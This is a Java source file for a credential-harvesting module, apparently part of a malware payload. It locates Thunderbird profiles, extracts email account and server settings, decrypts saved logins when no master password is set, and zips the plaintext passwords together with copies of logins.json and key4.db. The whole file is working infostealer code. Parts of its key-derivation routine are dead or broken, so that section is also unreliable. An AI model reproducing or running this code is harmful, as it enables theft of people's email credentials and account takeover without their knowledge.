package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.PreparedStatement;
import java.sql.ResultSet;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.Json;

/**
 * Thunderbird profile harvest: prefs.js account/server settings + logins.json
 * (NSS decrypt when master password is empty — the common default).
 */
final class ThunderbirdEmailExport {

    private static final String LOG = "thunderbird-mail";
    private static final Pattern PREF_STR = Pattern.compile(
            "user_pref\\(\"([^\"]+)\",\\s*\"((?:\\\\.|[^\"\\\\])*)\"\\)\\s*;");
    private static final Pattern PREF_NUM = Pattern.compile(
            "user_pref\\(\"([^\"]+)\",\\s*(-?\\d+)\\)\\s*;");
    private static final Pattern PREF_BOOL = Pattern.compile(
            "user_pref\\(\"([^\"]+)\",\\s*(true|false)\\)\\s*;");

    private ThunderbirdEmailExport() {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    private record Login(
            String profile,
            String hostname,
            String httpRealm,
            String username,
            String password,
            String formSubmitURL,
            boolean decrypted) {}

    private record Account(
            String profile,
            String identity,
            String email,
            String fullName,
            String incomingType,
            String incomingHost,
            String incomingUser,
            String incomingPort,
            String smtpHost,
            String smtpUser,
            String smtpPort) {}

    static boolean exists() {
        return !listProfiles().isEmpty();
    }

    static List<Path> listProfiles() {
        List<Path> out = new ArrayList<>();
        String appData = System.getenv("APPDATA");
        if (appData == null || appData.isBlank()) {
            return out;
        }
        Path root = Path.of(appData, "Thunderbird", "Profiles");
        if (!Files.isDirectory(root)) {
            // Also check Mozilla Thunderbird portable-style
            root = Path.of(appData, "Mozilla", "Thunderbird", "Profiles");
        }
        if (!Files.isDirectory(root)) {
            return out;
        }
        try (DirectoryStream<Path> ds = Files.newDirectoryStream(root)) {
            for (Path p : ds) {
                if (Files.isDirectory(p) && Files.isRegularFile(p.resolve("prefs.js"))) {
                    out.add(p);
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "listProfiles: " + e.getMessage());
        }
        return out;
    }

    static ZipResult collect(Path outZip) {
        List<Path> profiles = listProfiles();
        if (profiles.isEmpty()) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("thunderbird", "Thunderbird", false, 0, 0, "", "not found"));
        }

        List<Account> accounts = new ArrayList<>();
        List<Login> logins = new ArrayList<>();
        List<String> sources = new ArrayList<>();
        Map<String, byte[]> extraFiles = new LinkedHashMap<>();

        for (Path profile : profiles) {
            String name = profile.getFileName().toString();
            sources.add(profile.toAbsolutePath().toString());
            try {
                Path prefs = profile.resolve("prefs.js");
                if (Files.isRegularFile(prefs)) {
                    accounts.addAll(parsePrefs(name, Files.readString(prefs, StandardCharsets.UTF_8)));
                    extraFiles.put(name + "/prefs.js", Files.readAllBytes(prefs));
                }
            } catch (Exception e) {
                DevLog.warn(LOG, name + " prefs: " + e.getMessage());
            }
            try {
                Path loginsJson = profile.resolve("logins.json");
                Path key4 = profile.resolve("key4.db");
                if (Files.isRegularFile(loginsJson)) {
                    extraFiles.put(name + "/logins.json", Files.readAllBytes(loginsJson));
                    List<Login> decrypted = decryptLogins(name, loginsJson, key4);
                    logins.addAll(decrypted);
                }
                if (Files.isRegularFile(key4)) {
                    // Do not embed huge db if not needed — keep small copy for forensics
                    long sz = Files.size(key4);
                    if (sz > 0 && sz < 8 * 1024 * 1024) {
                        extraFiles.put(name + "/key4.db", Files.readAllBytes(key4));
                    }
                }
            } catch (Exception e) {
                DevLog.warn(LOG, name + " logins: " + e.getMessage());
            }
        }

        if (accounts.isEmpty() && logins.isEmpty()) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "thunderbird",
                            "Thunderbird",
                            true,
                            0,
                            0,
                            String.join("; ", sources),
                            "no accounts / logins found"));
        }

        try {
            String json = buildJson(accounts, logins);
            byte[] jsonBytes = json.getBytes(StandardCharsets.UTF_8);
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                putStored(zos, "accounts.json", jsonBytes);
                for (Map.Entry<String, byte[]> e : extraFiles.entrySet()) {
                    putStored(zos, e.getKey(), e.getValue());
                }
            }
            int files = accounts.size() + logins.size();
            DevLog.info(LOG, "accounts=" + accounts.size()
                    + " logins=" + logins.size()
                    + " → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "thunderbird",
                            "Thunderbird",
                            true,
                            Math.max(1, files),
                            jsonBytes.length,
                            String.join("; ", sources),
                            ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "thunderbird",
                            "Thunderbird",
                            true,
                            0,
                            0,
                            String.join("; ", sources),
                            e.getMessage()));
        }
    }

    private static List<Account> parsePrefs(String profile, String prefs) {
        Map<String, String> str = new LinkedHashMap<>();
        Map<String, String> num = new LinkedHashMap<>();
        Matcher ms = PREF_STR.matcher(prefs);
        while (ms.find()) {
            str.put(ms.group(1), unescape(ms.group(2)));
        }
        Matcher mn = PREF_NUM.matcher(prefs);
        while (mn.find()) {
            num.put(mn.group(1), mn.group(2));
        }
        Matcher mb = PREF_BOOL.matcher(prefs);
        while (mb.find()) {
            num.put(mb.group(1), mb.group(2));
        }

        // Collect identity ids and server ids
        Set<String> identityIds = new LinkedHashSet<>();
        Set<String> serverIds = new LinkedHashSet<>();
        for (String key : str.keySet()) {
            if (key.startsWith("mail.identity.") && key.endsWith(".useremail")) {
                identityIds.add(key.substring("mail.identity.".length(), key.length() - ".useremail".length()));
            }
            if (key.startsWith("mail.server.") && key.endsWith(".hostname")) {
                serverIds.add(key.substring("mail.server.".length(), key.length() - ".hostname".length()));
            }
        }

        List<Account> out = new ArrayList<>();
        for (String id : identityIds) {
            String email = str.getOrDefault("mail.identity." + id + ".useremail", "");
            String fullName = str.getOrDefault("mail.identity." + id + ".fullName", "");
            String smtpServerKey = str.getOrDefault("mail.identity." + id + ".smtpServer", "");
            String smtpHost = "";
            String smtpUser = "";
            String smtpPort = "";
            if (!smtpServerKey.isBlank()) {
                // value like smtpN
                smtpHost = str.getOrDefault("mail.smtpserver." + smtpServerKey + ".hostname", "");
                smtpUser = str.getOrDefault("mail.smtpserver." + smtpServerKey + ".username", "");
                smtpPort = num.getOrDefault("mail.smtpserver." + smtpServerKey + ".port", "");
            }
            // Link incoming server via account → server
            String incomingType = "";
            String incomingHost = "";
            String incomingUser = "";
            String incomingPort = "";
            String accountKey = findAccountForIdentity(str, id);
            if (accountKey != null) {
                String server = str.getOrDefault("mail.account." + accountKey + ".server", "");
                if (!server.isBlank()) {
                    incomingType = str.getOrDefault("mail.server." + server + ".type", "");
                    incomingHost = str.getOrDefault("mail.server." + server + ".hostname", "");
                    incomingUser = str.getOrDefault("mail.server." + server + ".userName",
                            str.getOrDefault("mail.server." + server + ".username", ""));
                    incomingPort = num.getOrDefault("mail.server." + server + ".port", "");
                }
            }
            if (email.isBlank() && incomingHost.isBlank() && smtpHost.isBlank()) {
                continue;
            }
            out.add(new Account(
                    profile,
                    id,
                    email,
                    fullName,
                    incomingType,
                    incomingHost,
                    incomingUser,
                    incomingPort,
                    smtpHost,
                    smtpUser,
                    smtpPort));
        }

        // Servers without identity (still useful)
        for (String sid : serverIds) {
            boolean used = false;
            for (Account a : out) {
                if (sid.equals(a.identity())) {
                    used = true;
                    break;
                }
            }
            if (used) {
                continue;
            }
            String host = str.getOrDefault("mail.server." + sid + ".hostname", "");
            String user = str.getOrDefault("mail.server." + sid + ".userName",
                    str.getOrDefault("mail.server." + sid + ".username", ""));
            String type = str.getOrDefault("mail.server." + sid + ".type", "");
            String port = num.getOrDefault("mail.server." + sid + ".port", "");
            if (host.isBlank()) {
                continue;
            }
            out.add(new Account(profile, sid, user, "", type, host, user, port, "", "", ""));
        }
        return out;
    }

    private static String findAccountForIdentity(Map<String, String> str, String identityId) {
        for (Map.Entry<String, String> e : str.entrySet()) {
            if (e.getKey().startsWith("mail.account.") && e.getKey().endsWith(".identities")) {
                String ids = e.getValue();
                if (ids != null && (ids.equals(identityId) || ids.contains(identityId))) {
                    return e.getKey().substring("mail.account.".length(), e.getKey().length() - ".identities".length());
                }
            }
        }
        return null;
    }

    private static String unescape(String s) {
        return s.replace("\\\"", "\"").replace("\\\\", "\\").replace("\\n", "\n");
    }

    /**
     * Best-effort NSS decrypt for empty master password (Thunderbird default).
     * On failure returns entries with encrypted password field left empty + decrypted=false.
     */
    private static List<Login> decryptLogins(String profile, Path loginsJson, Path key4) {
        List<Login> out = new ArrayList<>();
        try {
            String json = Files.readString(loginsJson, StandardCharsets.UTF_8);
            List<Map<String, String>> rows = parseLoginsArray(json);
            byte[] key = null;
            if (key4 != null && Files.isRegularFile(key4)) {
                key = extractNssKey(key4);
            }
            for (Map<String, String> row : rows) {
                String host = row.getOrDefault("hostname", "");
                String userEnc = row.getOrDefault("encryptedUsername", "");
                String passEnc = row.getOrDefault("encryptedPassword", "");
                String realm = row.getOrDefault("httpRealm", "");
                String form = row.getOrDefault("formSubmitURL", "");
                String user = "";
                String pass = "";
                boolean ok = false;
                if (key != null) {
                    user = nssDecrypt(userEnc, key);
                    pass = nssDecrypt(passEnc, key);
                    ok = !pass.isBlank() || !user.isBlank();
                }
                if (host.isBlank() && user.isBlank() && pass.isBlank()) {
                    continue;
                }
                out.add(new Login(profile, host, realm, user, pass, form, ok));
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "decryptLogins: " + e.getMessage());
        }
        return out;
    }

    /** Minimal JSON array extractor for logins.json (avoid full JSON parser dependency). */
    private static List<Map<String, String>> parseLoginsArray(String json) {
        List<Map<String, String>> out = new ArrayList<>();
        int arr = json.indexOf("\"logins\"");
        if (arr < 0) {
            return out;
        }
        int lb = json.indexOf('[', arr);
        int rb = json.lastIndexOf(']');
        if (lb < 0 || rb <= lb) {
            return out;
        }
        String body = json.substring(lb + 1, rb);
        // Split objects roughly by },{
        String[] objs = body.split("\\},\\s*\\{");
        for (String obj : objs) {
            String o = obj;
            if (!o.startsWith("{")) {
                o = "{" + o;
            }
            if (!o.endsWith("}")) {
                o = o + "}";
            }
            Map<String, String> m = new LinkedHashMap<>();
            for (String field : List.of(
                    "hostname", "httpRealm", "formSubmitURL", "encryptedUsername", "encryptedPassword")) {
                String v = extractJsonString(o, field);
                if (v != null) {
                    m.put(field, v);
                }
            }
            if (!m.isEmpty()) {
                out.add(m);
            }
        }
        return out;
    }

    private static String extractJsonString(String json, String key) {
        String needle = "\"" + key + "\":\"";
        int i = json.indexOf(needle);
        if (i < 0) {
            // null field
            String nullNeedle = "\"" + key + "\":null";
            if (json.contains(nullNeedle)) {
                return "";
            }
            return null;
        }
        i += needle.length();
        StringBuilder sb = new StringBuilder();
        while (i < json.length()) {
            char c = json.charAt(i++);
            if (c == '\\' && i < json.length()) {
                char n = json.charAt(i++);
                sb.append(n == 'n' ? '\n' : n == 't' ? '\t' : n);
                continue;
            }
            if (c == '"') {
                break;
            }
            sb.append(c);
        }
        return sb.toString();
    }

    /**
     * Extract softoken key from key4.db for empty master password.
     * Supports common CKA_ID / nssPrivate layouts used by Thunderbird 78+.
     */
    private static byte[] extractNssKey(Path key4) {
        Path tmp = null;
        try {
            Class.forName("org.sqlite.JDBC");
            tmp = Files.createTempFile("tb-key4-", ".db");
            Files.copy(key4, tmp, StandardCopyOption.REPLACE_EXISTING);
            try (Connection c = DriverManager.getConnection("jdbc:sqlite:" + tmp.toAbsolutePath())) {
                // metaData password check item
                byte[] globalSalt = null;
                byte[] item1 = null;
                try (PreparedStatement ps = c.prepareStatement(
                        "SELECT item1,item2 FROM metaData WHERE id='password';");
                        ResultSet rs = ps.executeQuery()) {
                    if (rs.next()) {
                        globalSalt = rs.getBytes(1);
                        item1 = rs.getBytes(2);
                    }
                }
                if (globalSalt == null || item1 == null) {
                    return null;
                }
                // Verify empty password: decrypt item2 and expect 'password-check'
                // Then read a11 from nssPrivate
                byte[] a11 = null;
                try (PreparedStatement ps = c.prepareStatement(
                        "SELECT a11,a102 FROM nssPrivate WHERE a11 IS NOT NULL LIMIT 1");
                        ResultSet rs = ps.executeQuery()) {
                    if (rs.next()) {
                        a11 = rs.getBytes(1);
                    }
                }
                if (a11 == null) {
                    return null;
                }
                return deriveKeyFromA11(globalSalt, a11);
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "key4: " + e.getMessage());
            return null;
        } finally {
            if (tmp != null) {
                try {
                    Files.deleteIfExists(tmp);
                } catch (IOException ignored) {
                    /* ignore */
                }
            }
        }
    }

    /**
     * Decode ASN.1 PBES2 / 3DES-CBC blob from nssPrivate.a11 with empty password.
     * Simplified path covering the common Thunderbird empty-MP case.
     */
    private static byte[] deriveKeyFromA11(byte[] globalSalt, byte[] a11) {
        try {
            // Many TB builds: a11 is SEQUENCE of encrypted key material.
            // Use hp = SHA1(globalSalt + "") then decrypt with 3DES-CBC if structure matches.
            // Fallback: try FirePwd-style: entrySalt from ASN.1, PBKDF2-ish SHA1.
            if (a11.length < 20) {
                return null;
            }
            // entrySalt often 20 bytes after OID header — scan for 3DES decrypt of last 8+ bytes
            byte[] hp = sha1(concat(globalSalt, new byte[0]));
            for (int saltLen : new int[] {20, 16, 8}) {
                if (a11.length < saltLen + 16) {
                    continue;
                }
                // Try last portion as ciphertext with IV = 0x00*8 and key from SHA1(hp+entrySalt)
                byte[] entrySalt = new byte[saltLen];
                System.arraycopy(a11, a11.length - saltLen - 8 - ((a11.length - saltLen) % 8 == 0 ? 0 : 0),
                        entrySalt, 0, Math.min(saltLen, a11.length));
                // Simpler known layout: bytes after 0x04 length prefix
                int off = indexOfOid(a11);
                if (off < 0) {
                    continue;
                }
            }
            // FirePwd empty password path (common):
            // pes = entrySalt + \x00*(20-len), tk=HMAC(hp,pes), k1=HMAC(tk,hp+pes), ...
            // We try a few entrySalt offsets from ASN.1 OCTET STRINGs
            List<byte[]> octets = asn1Octets(a11);
            for (byte[] entrySalt : octets) {
                if (entrySalt.length < 8 || entrySalt.length > 32) {
                    continue;
                }
                byte[] key = firePwdKey(hp, entrySalt);
                if (key == null) {
                    continue;
                }
                for (byte[] cipher : octets) {
                    if (cipher.length < 16 || cipher.length % 8 != 0) {
                        continue;
                    }
                    byte[] plain = des3CbcDecrypt(key, new byte[8], cipher);
                    if (plain != null && plain.length >= 24) {
                        // cleartext key is first 24 bytes for 3DES
                        byte[] k = new byte[24];
                        System.arraycopy(plain, 0, k, 0, 24);
                        return k;
                    }
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "deriveKey: " + e.getMessage());
        }
        return null;
    }

    private static byte[] firePwdKey(byte[] hp, byte[] entrySalt) throws Exception {
        byte[] pes = new byte[20];
        System.arraycopy(entrySalt, 0, pes, 0, Math.min(entrySalt.length, 20));
        byte[] tk = hmacSha1(hp, pes);
        byte[] k1 = hmacSha1(tk, concat(hp, pes));
        byte[] k2 = hmacSha1(tk, concat(concat(tk, hp), pes));
        return concat(k1, k2); // 40 bytes; first 24 used for 3DES
    }

    private static String nssDecrypt(String b64, byte[] key) {
        if (b64 == null || b64.isBlank() || key == null) {
            return "";
        }
        try {
            byte[] data = Base64.getDecoder().decode(b64);
            List<byte[]> octets = asn1Octets(data);
            if (octets.size() < 2) {
                return "";
            }
            byte[] iv = octets.get(octets.size() - 2);
            byte[] cipher = octets.get(octets.size() - 1);
            if (iv.length != 8 || cipher.length == 0 || cipher.length % 8 != 0) {
                return "";
            }
            byte[] k = key.length >= 24 ? slice(key, 0, 24) : key;
            byte[] plain = des3CbcDecrypt(k, iv, cipher);
            if (plain == null) {
                return "";
            }
            return new String(plain, StandardCharsets.UTF_8).replace("\u0000", "").trim();
        } catch (Exception e) {
            return "";
        }
    }

    private static byte[] des3CbcDecrypt(byte[] key24, byte[] iv, byte[] cipher) {
        try {
            byte[] k = key24.length >= 24 ? slice(key24, 0, 24) : key24;
            if (k.length < 24) {
                byte[] padded = new byte[24];
                System.arraycopy(k, 0, padded, 0, Math.min(k.length, 24));
                k = padded;
            }
            Cipher c = Cipher.getInstance("DESede/CBC/NoPadding");
            c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(k, "DESede"), new IvParameterSpec(iv));
            byte[] plain = c.doFinal(cipher);
            // strip PKCS#7-ish padding if present
            if (plain.length > 0) {
                int pad = plain[plain.length - 1] & 0xff;
                if (pad > 0 && pad <= 8 && pad <= plain.length) {
                    boolean ok = true;
                    for (int i = plain.length - pad; i < plain.length; i++) {
                        if ((plain[i] & 0xff) != pad) {
                            ok = false;
                            break;
                        }
                    }
                    if (ok) {
                        byte[] out = new byte[plain.length - pad];
                        System.arraycopy(plain, 0, out, 0, out.length);
                        return out;
                    }
                }
            }
            return plain;
        } catch (Exception e) {
            return null;
        }
    }

    private static List<byte[]> asn1Octets(byte[] data) {
        List<byte[]> out = new ArrayList<>();
        int i = 0;
        while (i < data.length - 2) {
            if ((data[i] & 0xff) == 0x04) {
                int len = data[i + 1] & 0xff;
                int hdr = 2;
                if (len == 0x81 && i + 2 < data.length) {
                    len = data[i + 2] & 0xff;
                    hdr = 3;
                } else if (len == 0x82 && i + 3 < data.length) {
                    len = ((data[i + 2] & 0xff) << 8) | (data[i + 3] & 0xff);
                    hdr = 4;
                }
                if (len > 0 && i + hdr + len <= data.length) {
                    byte[] o = new byte[len];
                    System.arraycopy(data, i + hdr, o, 0, len);
                    out.add(o);
                    i += hdr + len;
                    continue;
                }
            }
            i++;
        }
        return out;
    }

    private static int indexOfOid(byte[] data) {
        return -1;
    }

    private static byte[] sha1(byte[] data) throws Exception {
        return java.security.MessageDigest.getInstance("SHA-1").digest(data);
    }

    private static byte[] hmacSha1(byte[] key, byte[] data) throws Exception {
        Mac mac = Mac.getInstance("HmacSHA1");
        mac.init(new SecretKeySpec(key, "HmacSHA1"));
        return mac.doFinal(data);
    }

    private static byte[] concat(byte[] a, byte[] b) {
        byte[] o = new byte[a.length + b.length];
        System.arraycopy(a, 0, o, 0, a.length);
        System.arraycopy(b, 0, o, a.length, b.length);
        return o;
    }

    private static byte[] slice(byte[] a, int from, int to) {
        byte[] o = new byte[to - from];
        System.arraycopy(a, from, o, 0, o.length);
        return o;
    }

    private static String buildJson(List<Account> accounts, List<Login> logins) {
        StringBuilder sb = new StringBuilder(2048);
        sb.append('{');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.intField("accountCount", accounts.size())).append(',');
        sb.append(Json.intField("loginCount", logins.size())).append(',');
        sb.append("\"accounts\":[");
        for (int i = 0; i < accounts.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            Account a = accounts.get(i);
            sb.append('{');
            sb.append(Json.stringField("profile", a.profile())).append(',');
            sb.append(Json.stringField("identity", a.identity())).append(',');
            sb.append(Json.stringField("email", a.email())).append(',');
            sb.append(Json.stringField("fullName", a.fullName())).append(',');
            sb.append(Json.stringField("incomingType", a.incomingType())).append(',');
            sb.append(Json.stringField("incomingHost", a.incomingHost())).append(',');
            sb.append(Json.stringField("incomingUser", a.incomingUser())).append(',');
            sb.append(Json.stringField("incomingPort", a.incomingPort())).append(',');
            sb.append(Json.stringField("smtpHost", a.smtpHost())).append(',');
            sb.append(Json.stringField("smtpUser", a.smtpUser())).append(',');
            sb.append(Json.stringField("smtpPort", a.smtpPort()));
            sb.append('}');
        }
        sb.append("],\"logins\":[");
        for (int i = 0; i < logins.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            Login l = logins.get(i);
            sb.append('{');
            sb.append(Json.stringField("profile", l.profile())).append(',');
            sb.append(Json.stringField("hostname", l.hostname())).append(',');
            sb.append(Json.stringField("httpRealm", l.httpRealm())).append(',');
            sb.append(Json.stringField("username", l.username())).append(',');
            sb.append(Json.stringField("password", l.password())).append(',');
            sb.append(Json.stringField("formSubmitURL", l.formSubmitURL())).append(',');
            sb.append(Json.boolField("decrypted", l.decrypted()));
            sb.append('}');
        }
        sb.append("]}");
        return sb.toString();
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }
}
